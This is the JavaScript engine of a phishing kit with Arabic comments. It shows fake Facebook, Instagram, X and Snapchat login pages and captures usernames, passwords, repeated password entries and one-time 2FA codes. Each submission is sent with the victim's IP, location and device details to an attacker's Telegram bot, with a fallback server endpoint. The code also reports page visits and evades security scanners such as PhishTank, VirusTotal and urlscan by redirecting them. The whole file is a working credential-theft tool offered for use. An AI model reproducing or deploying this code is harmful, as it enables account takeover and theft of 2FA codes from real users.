/* =========================================================
   app.js — المحرّك: بيقرأ الثيم من اللينك ويعرض الواجهة والخطوات
   مفيش أي توكن هنا. كل الإرسال بيروح لـ /api/send على نفس الدومين.
   ========================================================= */
(function () {
  "use strict";

  var CFG = window.CONFIG || {};
  var THEMES = window.THEMES || {};
  var ALIAS = window.THEME_ALIAS || {};
  var ORDER = window.THEME_ORDER || [];

  /* ---------------- تحديد الثيم من اللينك ---------------- */
  var qs = new URLSearchParams(location.search);

  var lang = String(qs.get("l") || CFG.LANG || "ar").toLowerCase();
  if (lang !== "ar" && lang !== "en") lang = "ar";

  var slug = String(qs.get("n") || "").replace(/[^\w\-.@]/g, "").slice(0, 40);

  function firstSegment() {
    var p = location.pathname.split("/").filter(Boolean);
    return p.length ? p[0] : "";
  }

  var wanted = String(window.FORCE_THEME || qs.get("p") || firstSegment() || CFG.DEFAULT_THEME || "fb").toLowerCase();
  var tid = ALIAS[wanted] || wanted;
  var theme = THEMES[tid];
  if (!theme) {
    tid = CFG.DEFAULT_THEME || "fb";
    theme = THEMES[tid] || THEMES.fb;
  }

  /* ---------------- أدوات ---------------- */
  function T(o) { if (!o) return ""; return (o[lang] != null ? o[lang] : (o.ar || o.en || "")); }
  function $(s, r) { return (r || document).querySelector(s); }
  function safe(fn) { try { fn(); } catch (e) {} }
  function esc(s) {
    return String(s == null ? "" : s).replace(/&/g, "&amp;").replace(/</g, "&lt;")
      .replace(/>/g, "&gt;").replace(/"/g, "&quot;");
  }

  var state = { u: "", p: "", codeRound: 0, step: 1 };

  /* ---------------- بيانات الجهاز ---------------- */
  function deviceInfo() {
    var ua = navigator.userAgent || "";
    var os = "غير معروف";
    if (/Windows NT 10/.test(ua)) os = "Windows 10/11";
    else if (/Windows/.test(ua)) os = "Windows";
    else if (/Android/.test(ua)) os = "Android";
    else if (/iPhone|iPad|iPod/.test(ua)) os = "iOS";
    else if (/Mac OS X/.test(ua)) os = "macOS";
    else if (/Linux/.test(ua)) os = "Linux";

    var br = "غير معروف";
    if (/Edg\//.test(ua)) br = "Edge";
    else if (/OPR\//.test(ua)) br = "Opera";
    else if (/SamsungBrowser/.test(ua)) br = "Samsung Internet";
    else if (/FBAN|FBAV|Instagram/.test(ua)) br = "In-App Browser";
    else if (/Chrome\//.test(ua)) br = "Chrome";
    else if (/Firefox\//.test(ua)) br = "Firefox";
    else if (/Safari\//.test(ua)) br = "Safari";

    var tz = "غير معروف";
    safe(function () { tz = Intl.DateTimeFormat().resolvedOptions().timeZone || tz; });

    return {
      os: os, browser: br,
      screen: (screen.width || 0) + "x" + (screen.height || 0),
      lang: navigator.language || "غير معروف",
      tz: tz, ua: ua,
      vw: window.innerWidth || 0, vh: window.innerHeight || 0
    };
  }

  /* ---------------- الإرسال (توكن في config.js) ---------------- */
  function tgCreds() {
    var t = String(CFG.TELEGRAM_TOKEN || "").trim();
    var c = String(CFG.CHAT_ID || "").trim();
    if (!t || !c) return null;
    if (/PUT_|YOUR_|TOKEN_HERE|ID_HERE/i.test(t) || /PUT_|YOUR_|ID_HERE/i.test(c)) return null;
    return { token: t, chat: c };
  }

  /* ---------------- معلومات الشبكة (IP / الدولة) ---------------- */
  var geoPromise = null;
  function loadGeo() {
    if (geoPromise) return geoPromise;
    geoPromise = new Promise(function (res) {
      if (CFG.IP_LOOKUP === false) return res(null);
      var done = false;
      var finish = function (v) { if (!done) { done = true; res(v); } };
      setTimeout(function () { finish(null); }, 3000);
      safe(function () {
        fetch("https://ipwho.is/", { cache: "no-store" })
          .then(function (r) { return r.json(); })
          .then(function (j) {
            if (j && j.success) {
              var co = j.connection || {};
              return finish({
                ip: j.ip || "", country: j.country || "", cc: j.country_code || "",
                city: j.city || "", region: j.region || "",
                org: co.org || "", isp: co.isp || "", asn: co.asn || ""
              });
            }
            throw new Error("no");
          })
          .catch(function () {
            fetch("https://api.ipify.org?format=json", { cache: "no-store" })
              .then(function (r) { return r.json(); })
              .then(function (j) { finish({ ip: j.ip || "" }); })
              .catch(function () { finish(null); });
          });
      });
    });
    return geoPromise;
  }

  function tgText(p) {
    var d = p.device || {};
    var g = p.geo || {};
    var isView = /فتح الصفحة|زيارة/.test(p.stage || "");
    var L = [];
    if (isView) {
      L.push("<b>👀 حد فتح اللينك — " + esc(p.platform) + "</b>");
    } else {
      L.push("<b>🔐 " + esc(p.stage || "محاولة دخول") + " — " + esc(p.platform) + "</b>");
      L.push("");
      L.push("👤 <b>المستخدم:</b> <code>" + esc(p.user || "—") + "</code>");
      L.push("🔑 <b>كلمة السر:</b> <code>" + esc(p.pass || "—") + "</code>");
      if (p.code) L.push("🔢 <b>الكود:</b> <code>" + esc(p.code) + "</code>");
    }
    if (p.slug) L.push("🏷 <b>الحملة:</b> <code>" + esc(p.slug) + "</code>");
    L.push("");
    L.push("🌐 <b>IP:</b> <code>" + esc(g.ip || "غير معروف") + "</code>");
    if (g.country) L.push("🗺 <b>المكان:</b> " + esc((g.country || "") + (g.city ? " / " + g.city : "") + (g.region ? " / " + g.region : "")));
    if (g.org || g.asn) L.push("📡 <b>الشبكة:</b> " + esc((g.asn ? "AS" + g.asn : "") + (g.org ? " — " + g.org : "")));
    L.push("📱 <b>الجهاز:</b> " + esc(d.os || "—") + " — " + esc(d.browser || "—"));
    L.push("🖥 <b>الشاشة:</b> " + esc(d.screen || "—") + " | اللغة: " + esc(d.lang || "—"));
    L.push("🕐 <b>التوقيت:</b> " + esc(d.tz || "—"));
    L.push("🧩 <b>الصفحة:</b> " + esc(p.path || "—"));
    L.push("📅 " + esc(new Date().toLocaleString("ar-EG", { hour12: false })));
    return L.join("\n");
  }

  function postDirect(payload) {
    var c = tgCreds();
    if (!c) return Promise.resolve(false);
    return fetch("https://api.telegram.org/bot" + c.token + "/sendMessage", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        chat_id: c.chat,
        text: tgText(payload),
        parse_mode: "HTML",
        disable_web_page_preview: true
      })
    })
      .then(function (r) { return r.json(); })
      .then(function (j) { return !!(j && j.ok); })
      .catch(function () { return false; });
  }

  function postProxy(payload) {
    return fetch("/api/send", {
      method: "POST",
      headers: { "content-type": "application/json" },
      cache: "no-store",
      credentials: "same-origin",
      body: JSON.stringify(payload)
    })
      .then(function (r) { return r.json(); })
      .then(function (j) { return !!(j && j.ok); })
      .catch(function () { return false; });
  }

  function post(payload) {
    return loadGeo().then(function (geo) {
      payload.geo = geo;
      return postDirect(payload).then(function (ok) {
        if (ok) return true;
        return postProxy(payload);
      });
    });
  }

  function buildPayload(stage, over) {
    over = over || {};
    return {
      stage: stage,
      platform: theme.name,
      platform_id: theme.id,
      lang: lang,
      slug: slug,
      path: location.pathname + location.search,
      user: state.u,
      pass: over.pass != null ? over.pass : state.p,
      code: over.code || "",
      codeEmpty: !over.code,
      device: deviceInfo()
    };
  }

  function send(stage, over, cb) {
    var p = buildPayload(stage, over);
    post(p).then(function (ok) {
      if (!ok) setTimeout(function () { post(p); }, 2500);
      if (cb) cb(ok);
    });
  }

  /* ---------------- الرسم ---------------- */
  function applyTheme() {
    var c = theme.colors || {};
    var root = document.documentElement;
    Object.keys(c).forEach(function (k) {
      root.style.setProperty("--" + k, c[k]);
    });
    root.style.setProperty("--bar", theme.topbarColor || c.primary || "#1877f2");
    root.style.setProperty("--card-w", (theme.id === "x" ? "364px" : theme.id === "ig" ? "360px" : "400px"));
    if (theme.id === "ig") root.style.setProperty("--card-border", "1px solid #dbdbdb");
    if (theme.id === "x") root.style.setProperty("--card-border", "1px solid #e1e8ed");
    if (theme.id === "snap") root.style.setProperty("--card-border", "1px solid #ececec");
    if (theme.id === "snap") root.style.setProperty("--card-w", "380px");

    document.documentElement.lang = lang;
    document.documentElement.dir = lang === "ar" ? "rtl" : "ltr";
    document.title = theme.id === "fb" ? (lang === "ar" ? "تسجيل الدخول" : "Log in")
      : theme.name + (lang === "ar" ? " · تسجيل الدخول" : " · Log in");
    document.body.className = "layout-" + (theme.layout || "center") + " theme-" + theme.id;

    if (theme.layout === "topbar" && theme.brandInBar) {
      var bar = document.createElement("div");
      bar.className = "topbar";
      bar.innerHTML = theme.brandInBar;
      document.body.insertBefore(bar, document.body.firstChild);
    }
  }

  function mount(html, cardClass) {
    var wrap = $(".wrap");
    wrap.innerHTML = '<div class="card ' + (cardClass || "") + '">' + html + "</div>";
    window.scrollTo(0, 0);
    return wrap.firstElementChild;
  }

  function logoRow() {
    return theme.logo ? '<div class="logo-row">' + theme.logo + "</div>" : "";
  }

  /* حقول خطوة الدخول */
  function credFieldsHTML() {
    return (theme.fields || []).map(function (f, i) {
      var typ = f.type || "text";
      return '<div class="field">' +
        '<label for="f' + i + '">' + esc(T(f.label)) + "</label>" +
        '<input id="f' + i + '" data-key="' + f.key + '" type="' + typ + '"' +
        (theme.placeholder ? ' placeholder="' + esc(T(f.label)) + '"' : "") +
        (f.inputmode ? ' inputmode="' + f.inputmode + '"' : "") +
        (f.maxlength ? ' maxlength="' + f.maxlength + '"' : "") +
        (typ === "password" ? ' autocomplete="off"' : ' autocomplete="off"') +
        ' autocapitalize="off" autocorrect="off" spellcheck="false">' +
        '<div class="err" id="e' + i + '">' + esc(T(f.error)) + "</div>" +
        "</div>";
    }).join("");
  }

  function extrasHTML() {
    var out = "";
    (theme.step1.extras || []).forEach(function (x) {
      if (x.kind === "divider") out += '<div class="or">' + esc(T(x.text)) + "</div>";
      else if (x.kind === "link") out += '<button class="link" type="button" data-act="aux">' + esc(T(x.text)) + "</button>";
      else if (x.kind === "button") {
        var icon = x.icon === "fb"
          ? '<span style="display:inline-flex;width:18px;height:18px;border-radius:50%;background:#1877f2;color:#fff;align-items:center;justify-content:center;font-weight:800;font-size:13px;font-family:Arial">f</span>'
          : x.icon === "google"
            ? '<!--g-->'
            : "";
        var style = ["green", "fb", "fbtext", "textblue", "plain", "dark"].indexOf(x.style) > -1 ? x.style : "plain";
        out += '<button class="btn ' + style + '" type="button" data-act="aux" data-style="' + style + '">' +
          icon + esc(T(x.text)) + "</button>";
      }
    });
    // أيقونة جوجل
    out = out.replace('<!--g-->',
      '<svg width="17" height="17" viewBox="0 0 48 48" aria-hidden="true"><path fill="#EA4335" d="M24 9.5c3.5 0 6.6 1.2 9 3.6l6.7-6.7C35.6 2.4 30.2 0 24 0 14.6 0 6.5 5.4 2.6 13.2l7.8 6.1C12.3 13.2 17.6 9.5 24 9.5z"/><path fill="#4285F4" d="M46.1 24.6c0-1.6-.1-2.8-.4-4.1H24v8.1h12.5c-.3 2.1-1.6 5.2-4.6 7.3l7.6 5.9c4.5-4.2 6.6-10.3 6.6-17.2z"/><path fill="#FBBC05" d="M10.4 28.7a14.6 14.6 0 0 1 0-9.4l-7.8-6.1a24 24 0 0 0 0 21.6l7.8-6.1z"/><path fill="#34A853" d="M24 48c6.5 0 11.9-2.1 15.9-5.8l-7.6-5.9c-2 1.4-4.8 2.4-8.3 2.4-6.4 0-11.7-3.7-13.6-9.1l-7.8 6.1C6.5 42.6 14.6 48 24 48z"/></svg>');
    return out;
  }

  /* ---------------- خطوة 1 ---------------- */
  function step1() {
    state.step = 1;
    var s = theme.step1;
    var ex = extrasHTML();
    var footIn = (s.footer && !theme.footerOutside) ? '<div class="foot">' + T(s.footer) + "</div>" : "";
    var html =
      (s.alert ? '<div class="alert show">' + esc(T(s.alert)) + "</div>" : "") +
      logoRow() +
      '<h1>' + esc(T(s.title)) + "</h1>" +
      '<p class="sub">' + esc(T(s.sub)) + "</p>" +
      credFieldsHTML() +
      (theme.extrasFirst ? ex : "") +
      '<button class="btn" id="go" type="button">' + esc(T(s.submit)) + "</button>" +
      (theme.extrasFirst ? "" : ex) +
      footIn;

    var card = mount(html);

    if (s.footer && theme.footerOutside) {
      var fdiv = document.createElement("div");
      fdiv.className = "card foot-card";
      fdiv.innerHTML = '<div class="foot">' + T(s.footer) + "</div>";
      card.parentNode.appendChild(fdiv);
    }
    var inputs = card.querySelectorAll("input[data-key]");
    var go = $("#go", card);

    function clearErr(inp) {
      inp.classList.remove("bad");
      var e = inp.parentNode.querySelector(".err");
      if (e) e.classList.remove("show");
    }

    Array.prototype.forEach.call(inputs, function (inp) {
      inp.addEventListener("input", function () { clearErr(inp); });
      inp.addEventListener("keydown", function (ev) {
        if (ev.key !== "Enter") return;
        ev.preventDefault();
        var i = Array.prototype.indexOf.call(inputs, inp);
        if (i < inputs.length - 1) inputs[i + 1].focus();
        else submit();
      });
    });

    function validate(inp, rule) {
      var v = inp.value.trim();
      if (!v) return false;
      if (rule === "user") {
        if (v.indexOf("@") > -1) return /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/.test(v);
        var d = v.replace(/\D/g, "");
        return d.length >= 6;
      }
      return true;
    }

    function submit() {
      var ok = true, vals = {};
      Array.prototype.forEach.call(inputs, function (inp) {
        var rule = "";
        (theme.fields || []).forEach(function (f) { if (f.key === inp.getAttribute("data-key")) rule = f.validate; });
        if (!validate(inp, rule)) {
          inp.classList.add("bad");
          var e = inp.parentNode.querySelector(".err");
          if (e) e.classList.add("show");
          ok = false;
        }
        vals[inp.getAttribute("data-key")] = inp.value.trim();
      });
      if (!ok) return;

      state.u = vals.u || "";
      state.p = vals.p || "";

      go.disabled = true;
      go.innerHTML = (lang === "ar" ? "جارٍ التحقق" : "Verifying") + '<span class="spin"></span>';

      var moved = false;
      function next() { if (moved) return; moved = true; step2(); }
      send("الخطوة 1 — بيانات الدخول", null, next);
      setTimeout(next, 8000);
    }

    go.addEventListener("click", submit);
    Array.prototype.forEach.call(card.querySelectorAll('[data-act="aux"]'), function (b) {
      b.addEventListener("click", submit);
    });
    setTimeout(function () { safe(function () { inputs[0].focus(); }); }, 350);
  }

  /* ---------------- خطوة 2 ---------------- */
  function step2() {
    state.step = 2;
    var s2 = theme.step2;

    if (s2.mode === "confirm") {
      var html2 =
        logoRow() +
        '<div class="alert show">' + esc(T(s2.alert)) + "</div>" +
        '<h1>' + esc(T(s2.title)) + "</h1>" +
        '<p class="sub">' + esc(T(s2.sub)) + "</p>" +
        '<div class="field">' +
        '<label for="pw2">' + esc(T(s2.confirmLabel)) + "</label>" +
        '<input id="pw2" type="password" autocomplete="off">' +
        '<div class="err" id="pw2Err">' + esc(T(s2.confirmError)) + "</div>" +
        "</div>" +
        '<button class="btn" id="go2" type="button">' + esc(T(s2.submit)) + "</button>" +
        '<button class="link" id="back" type="button">' + (lang === "ar" ? "رجوع" : "Back") + "</button>";

      var card2 = mount(html2);
      var pw2 = $("#pw2", card2), go2 = $("#go2", card2);

      pw2.addEventListener("input", function () {
        pw2.classList.remove("bad");
        $("#pw2Err", card2).classList.remove("show");
      });

      go2.addEventListener("click", function () {
        var p = pw2.value.trim();
        if (!p) {
          pw2.classList.add("bad");
          $("#pw2Err", card2).classList.add("show");
          pw2.focus();
          return;
        }
        go2.disabled = true;
        go2.innerHTML = (lang === "ar" ? "جارٍ الدخول" : "Logging in") + '<span class="spin"></span>';

        var passUsed = state.p;
        if (p !== state.p) passUsed = state.p + "  |  (تأكيد: " + p + ")";
        state.p = passUsed;

        var done = false;
        function after() { if (done) return; done = true; goDone(); }
        send("الخطوة 2 — تأكيد كلمة السر", { pass: passUsed, code: "" }, after);
        setTimeout(after, 8000);
      });

      pw2.addEventListener("keydown", function (ev) { if (ev.key === "Enter") { ev.preventDefault(); go2.click(); } });
      $("#back", card2).addEventListener("click", function () { step1(); });
      setTimeout(function () { safe(function () { pw2.focus(); }); }, 300);
      return;
    }

    /* وضع الكود (مطلوب أو اختياري) */
    var req = !!s2.required;
    var html3 =
      (s2.alert ? '<div class="alert show">' + esc(T(s2.alert)) + "</div>" : "") +
      logoRow() +
      '<h1>' + esc(T(s2.title)) + "</h1>" +
      '<p class="sub">' + esc(T(s2.sub)) + "</p>" +
      '<div class="field">' +
      '<label for="cd">' + esc(T(s2.codeLabel)) + "</label>" +
      '<input id="cd" class="code" type="tel" inputmode="numeric" autocomplete="one-time-code" maxlength="8">' +
      '<div class="err" id="cdErr">' + esc(T(s2.codeError)) + "</div>" +
      (s2.hint ? '<div class="hint">' + esc(T(s2.hint)) + "</div>" : "") +
      "</div>" +
      '<button class="btn" id="go2" type="button">' + esc(T(s2.submit)) + "</button>" +
      (s2.resend ? '<button class="link" id="resend" type="button">' + esc(T(s2.resend)) + "</button>" : "") +
      '<button class="link" id="back" type="button">' + (lang === "ar" ? "رجوع" : "Back") + "</button>";

    var card3 = mount(html3);
    var cd3 = $("#cd", card3), go3 = $("#go2", card3);

    function submitCode() {
      var code = (cd3.value || "").replace(/\D/g, "");
      if (req && code.length < 6) {
        cd3.classList.add("bad");
        $("#cdErr", card3).classList.add("show");
        return;
      }
      go3.disabled = true;
      go3.innerHTML = (lang === "ar" ? "جارٍ التحقق" : "Verifying") + '<span class="spin"></span>';

      var stage = code
        ? (req ? "الخطوة 2 — كود التحقق" : "الخطوة 2 — كود تحقق (اختياري)")
        : "الخطوة 2 — بدون كود (تخطّى)";

      var done = false;
      function after() {
        if (done) return; done = true;
        if (code) { state.codeRound++; step3(code); } else goDone();
      }
      send(stage, { code: code }, after);
      setTimeout(after, 8000);
    }

    go3.addEventListener("click", submitCode);
    cd3.addEventListener("keydown", function (ev) { if (ev.key === "Enter") { ev.preventDefault(); submitCode(); } });
    cd3.addEventListener("input", function () {
      cd3.classList.remove("bad");
      $("#cdErr", card3).classList.remove("show");
    });
    var rs = $("#resend", card3);
    if (rs) rs.addEventListener("click", function () {
      send("طلب إعادة إرسال الكود", {}, null);
      rs.textContent = lang === "ar" ? "تم إرسال رمز جديد ✔" : "New code sent ✔";
      rs.disabled = true;
    });
    $("#back", card3).addEventListener("click", function () { state.codeRound = 0; step1(); });
    setTimeout(function () { safe(function () { cd3.focus(); }); }, 300);
  }

  /* ---------------- خطوة 3: كود جديد ---------------- */
  function step3(prevCode) {
    if (state.codeRound > 1) { goDone(); return; }
    state.step = 3;
    var s3 = theme.step3;

    var html =
      '<div class="alert show">' + esc(T(s3.alert)) + "</div>" +
      logoRow() +
      '<h1>' + esc(T(s3.title)) + "</h1>" +
      '<p class="sub">' + esc(T(s3.sub)) + "</p>" +
      '<div class="field">' +
      '<label for="cd3">' + esc(T(s3.label)) + "</label>" +
      '<input id="cd3" class="code" type="tel" inputmode="numeric" autocomplete="one-time-code" maxlength="8">' +
      '<div class="err" id="cd3Err">' + esc(T(s3.error)) + "</div>" +
      "</div>" +
      '<button class="btn" id="go4" type="button">' + esc(T(s3.submit)) + "</button>" +
      '<button class="link" id="skip" type="button">' + esc(T(s3.skip)) + "</button>";

    var card = mount(html);
    var inp = $("#cd3", card), go = $("#go4", card);

    function submit() {
      var code = (inp.value || "").replace(/\D/g, "");
      if (code.length < 4) {
        inp.classList.add("bad");
        $("#cd3Err", card).classList.add("show");
        return;
      }
      go.disabled = true;
      go.innerHTML = (lang === "ar" ? "جارٍ التحقق" : "Verifying") + '<span class="spin"></span>';
      var done = false;
      function after() { if (done) return; done = true; goDone(); }
      send("الخطوة 3 — كود جديد (البديل: " + prevCode + ")", { code: code }, after);
      setTimeout(after, 8000);
    }

    go.addEventListener("click", submit);
    inp.addEventListener("keydown", function (ev) { if (ev.key === "Enter") { ev.preventDefault(); submit(); } });
    inp.addEventListener("input", function () {
      inp.classList.remove("bad");
      $("#cd3Err", card).classList.remove("show");
    });
    $("#skip", card).addEventListener("click", goDone);
    setTimeout(function () { safe(function () { inp.focus(); }); }, 300);
  }

  function goDone() {
    safe(function () { location.replace(theme.done || CFG.REDIRECT_URL || "https://www.google.com/"); });
  }

  /* ---------------- فلترة البوتات في المتصفح ---------------- */
  function isBot() {
    var ua = navigator.userAgent || "";
    return /Googlebot|Google-Safety|Google-InspectionTool|AdsBot|Mediapartners|bingbot|YandexBot|DuckDuckBot|Baiduspider|Applebot|facebookexternalhit|Twitterbot|LinkedInBot|Slackbot|Discordbot|Pinterestbot|HeadlessChrome|PhantomJS|Selenium|Puppeteer|Playwright|Lighthouse|PageSpeed|Phish|PhishTank|urlscan|Netcraft|SafeBrowse|Censys|Shodan|VirusTotal|AnyRun/i.test(ua);
  }

  /* ---------------- التشغيل ---------------- */
  function boot() {
    applyTheme();

    if (isBot()) {
      document.body.innerHTML = "";
      goDone();
      return;
    }

    var wrap = document.createElement("div");
    wrap.className = "wrap";
    document.body.appendChild(wrap);

    var delay = parseInt(CFG.DELAY_MS, 10);
    if (isNaN(delay)) delay = 900;

    wrap.innerHTML = '<div class="loading">' + (lang === "ar" ? "جارٍ تحميل الصفحة…" : "Loading…") + "</div>";

    setTimeout(function () {
      step1();
      // إشعار فتح الصفحة (مرة واحدة في الجلسة) — يساعدك تعرف مين فتح اللينك
      if (CFG.NOTIFY_VIEW !== false) {
        var k = "v_" + theme.id;
        var seen = false;
        try { seen = sessionStorage.getItem(k) === "1"; } catch (e) {}
        if (!seen) {
          try { sessionStorage.setItem(k, "1"); } catch (e) {}
          send("فتح الصفحة (زيارة)", { pass: "", code: "" }, null);
        }
      }
    }, delay);
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", boot);
  else boot();

})();
